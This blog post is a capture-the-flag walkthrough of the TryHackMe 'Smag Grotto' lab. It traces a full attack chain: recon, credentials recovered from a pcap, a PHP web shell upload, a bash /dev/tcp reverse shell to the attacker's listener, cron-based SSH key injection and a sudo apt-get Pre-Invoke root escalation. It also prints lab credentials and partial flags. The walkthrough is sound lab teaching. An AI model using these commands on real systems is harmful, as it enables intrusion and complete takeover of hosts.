---
layout: post
title: "Smag Grotto: A Walkthrough with Wireshark Analysis and Privilege Escalation"
date: 2026-04-18 11:00:00 +0800
categories: [Walkthroughs, Web Security]
tags: [TryHackMe, Web, Privesc, Cron, Sudo]
platform: TryHackMe
difficulty: Easy
author: dreaith
---

Hello everyone! I'm trying to stay consistent, take on more challenges, and keep learning, so thanks for following along. Let's solve this room!

Room Link: [tryhackme.com/room/smaggrotto](https://tryhackme.com/room/smaggrotto)

**Challenge Name:** Smag
**Difficulty:** Easy
**Category:** Web, Privilege Escalation, Cron, Sudo

## 1. Scenario

All we get is a machine's IP address. The goal is to get root and grab both the user and root flags.

## 2. Reconnaissance

First, I added the target's hostname to `/etc/hosts`:

```bash
echo "10.48.186.220 smag.thm" | sudo tee -a /etc/hosts
```

### 2.1 NMAP

Before anything else, I wanted to know what was exposed on the box, so I ran a full TCP port scan with service and version detection:

```bash
nmap -sC -sV -p- smag.thm
```

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-17 10:33 -0400
Nmap scan report for smag.thm (10.48.186.220)
Host is up (0.11s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 74:e0:e1:b4:05:85:6a:15:68:7e:16:da:f2:c7:6b:ee (RSA)
|   256 bd:43:62:b9:a1:86:51:36:f8:c7:df:f9:0f:63:8f:a3 (ECDSA)
|_  256 f9:e7:da:07:8f:10:af:97:0b:32:87:c9:32:d7:1b:76 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Smag
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Only two ports were open: SSH on 22 and HTTP on 80. SSH wasn't useful without credentials, so the web server was the obvious place to look next.

### 2.2 Directory Enumeration using Gobuster

The homepage didn't give me much, so I brute-forced directories to find pages that weren't linked from it:

```bash
gobuster dir -u http://smag.thm -w /usr/share/wordlists/dirb/common.txt
```

```
.hta.html          (Status: 403) [Size: 273]
.htpasswd          (Status: 403) [Size: 273]
.htaccess          (Status: 403) [Size: 273]
index.php          (Status: 200) [Size: 402]
mail               (Status: 301) [Size: 303] [--> http://smag.thm/mail/]
server-status      (Status: 403) [Size: 273]
Progress: 4613 / 4613 (100.00%)
Finished
```

The interesting result is `/mail`. Visiting `http://smag.thm/mail/` shows a small webmail page, and one of the emails has a pcap file attached.

![The /mail "email2web" interface showing the Network Migration email thread with an attached pcap](/assets/img/posts/smag-grotto/01-webmail.png)
{: .shadow width="900" }

The emails are shown through software called "email2web". Here's the thread:

> **Network Migration**, Due to the exponential growth of our platform, and thus the need for more systems, we need to migrate everything from our current 192.168.33.0/24 network to the 10.10.0.0/8 network. The previous engineer had done some network traces so hopefully they will give you an idea of how our systems are addressed.
>
> **Re: Network Migration**, I tried downloading the file but I found an anomaly in the attached file, could you please tell me what has happened here?
>
> **Re: Network Migration**, Hi Uzi, as the previous developer had found a bug in the email2web software that he has been unable to fix, could you please download all attachments with wget until further notice, thank you.

## 3. Finding the Subdomain

The last email says to download attachments with `wget`, so that's what I did:

```bash
wget http://smag.thm/aW1wb3J0YW50/dHJhY2Uy.pcap
```

![Fetching the pcap attachment with wget from the terminal](/assets/img/posts/smag-grotto/02-wget-pcap.png)
{: .shadow width="900" }

I opened the pcap in Wireshark and filtered for HTTP traffic. There was a **POST** request that looked like a login, so I followed that TCP stream to see the whole request.

![Wireshark showing the POST /login.php request with the username/password form fields highlighted](/assets/img/posts/smag-grotto/03-wireshark-post.png)
{: .shadow width="900" }

The capture had a login with what looked like admin credentials. I also spotted a DNS query for a subdomain I hadn't seen before:

```
development.smag.thm
```

So there was a second site that directory brute forcing couldn't have found. I added it to `/etc/hosts`:

```bash
echo "10.48.186.220 development.smag.thm" | sudo tee -a /etc/hosts
```

And here's the body of that POST request, with the credentials in plain text:

```
POST /login.php HTTP/1.1
Host: development.smag.thm
...
Content-Type: application/x-www-form-urlencoded

username=helpdesk&password=cM4nG3M3_n0w
```

## 4. Exploiting the File Upload

I went to `http://development.smag.thm` and logged in with `helpdesk` / `cM4nG3M3_n0w` from the pcap, which got me into the admin area:

![Logging into development.smag.thm/login.php with the helpdesk credentials](/assets/img/posts/smag-grotto/04-login-page.png)
{: .shadow width="900" }

The admin area is a file manager that allows uploads, so I uploaded a PHP web shell and opened it in the browser. The shell page has an "Enter a command" box that runs commands on the server.

First, I started a netcat listener on my machine:

```bash
nc -lvnp 4444
```

Then I typed this reverse shell command into the box:

```bash
bash -c 'exec bash -i &>/dev/tcp/10.48.101.4/4444 <&1'
```

![The "Enter a command" box on the uploaded shell page, used to trigger the reverse shell payload](/assets/img/posts/smag-grotto/05-command-box.png)
{: .shadow width="900" }

The listener caught a shell as `www-data`:

```
listening on [any] 4444 ...
connect to [10.48.101.4] from (UNKNOWN) [10.48.186.220] 57128
bash: cannot set terminal process group (720): Inappropriate ioctl for device
bash: no job control in this shell
www-data@smag:/var/www/development.smag.thm$
```

## 5. Stabilizing the Shell

The raw shell is clumsy (no tab completion, and Ctrl+C kills it), so I upgraded it once I was connected:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl+Z
stty raw -echo
fg
```

Now I had a proper interactive shell.

## 6. Privilege Escalation (Cron Job Abuse)

With a stable shell as `www-data`, I looked for anything that runs automatically as root. The first place to check is the system crontab:

```bash
cat /etc/crontab
```

```
# /etc/crontab: system-wide crontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user command
17 * * * *   root  cd / && run-parts --report /etc/cron.hourly
25 6 * * *   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report ... )
47 6 * * 7   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report ... )
52 6 1 * *   root  test -x /usr/sbin/anacron || ( cd / && run-parts --report ... )
* * * * *    root  /bin/cat /opt/.backups/jake_id_rsa.pub.backup > /home/jake/.ssh/authorized_keys
```

The last line stood out: every minute, root copies `/opt/.backups/jake_id_rsa.pub.backup` into jake's `authorized_keys` file. Whoever controls that backup file controls who can log in as jake. So I checked whether I could write to it:

```bash
ls -la /opt/.backups/jake_id_rsa.pub.backup
# -rw-rw-rw- 1 root root 563 Jun  5  2020 /opt/.backups/jake_id_rsa.pub.backup

ls -ld /opt/.backups
# drwxr-xr-x 2 root root 4096 Jun  4  2020 /opt/.backups
```

The backup file is writable by everyone (`-rw-rw-rw-`). No clever exploit needed: I could overwrite it with my own public key and let the cron job do the rest.

### 6.1 Generating Our Own SSH Key

I made a new SSH key pair on my machine just for this box:

```bash
ssh-keygen -t rsa -b 4096 -f ~/.ssh/smag_grotto
cat ~/.ssh/smag_grotto.pub
```

Then, from the `www-data` shell, I overwrote the backup file with my public key. Within a minute, the cron job copies it into jake's `authorized_keys`:

```bash
echo "ssh-rsa AAAAB3NzaC1yc2E... root@kali" > /opt/.backups/jake_id_rsa.pub.backup
```

After waiting a minute for the cron job, I logged in as jake with my private key:

```bash
ssh -i ~/.ssh/smag_grotto jake@smag.thm
```

It worked. I was jake.

## 7. Privilege Escalation (Sudo apt-get)

Next I checked what jake can run as root:

```bash
sudo -l
```

```
User jake may run the following commands:
    (ALL : ALL) NOPASSWD: /usr/bin/apt-get
```

Jake can run `apt-get` as root without a password. That sounds harmless, but `apt-get` has a `-o` option for setting config values, including a `Pre-Invoke` hook that runs a command before the update. Since `apt-get` is running as root, the hook does too:

```bash
sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
```

```
┌──(root㉿kali)-[~]
└─# ssh -i ~/.ssh/smag_grotto jake@10.48.186.220
...
Welcome to Ubuntu 16.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
```

That gave me a root shell right away. No exploit code, just one config option.

![Root shell obtained via the apt-get Pre-Invoke hook, reading both root.txt and user.txt flags](/assets/img/posts/smag-grotto/page-11.png)
{: .shadow width="900" }

## 8. Flags

With root, I grabbed both flags:

```
jake@smag:~$ sudo -l
User jake may run the following commands on smag:
    (ALL : ALL) NOPASSWD: /usr/bin/apt-get
jake@smag:~$ sudo apt-get update -o APT::Update::Pre-Invoke::=/bin/sh
# cat /root/root.txt
uJr6zRgetaniyHVRqqL5--------
# cat /home/jake/user.txt
iusGorV7EbmxM5AuIe2w4-------
```

## Conclusion

This box is a realistic attack chain:

**web upload → reverse shell → cron abuse → SSH as user → sudo apt-get breakout → root.**

The lesson: small misconfigurations, like a world-writable backup file or a loose sudo rule, can add up to full root access.
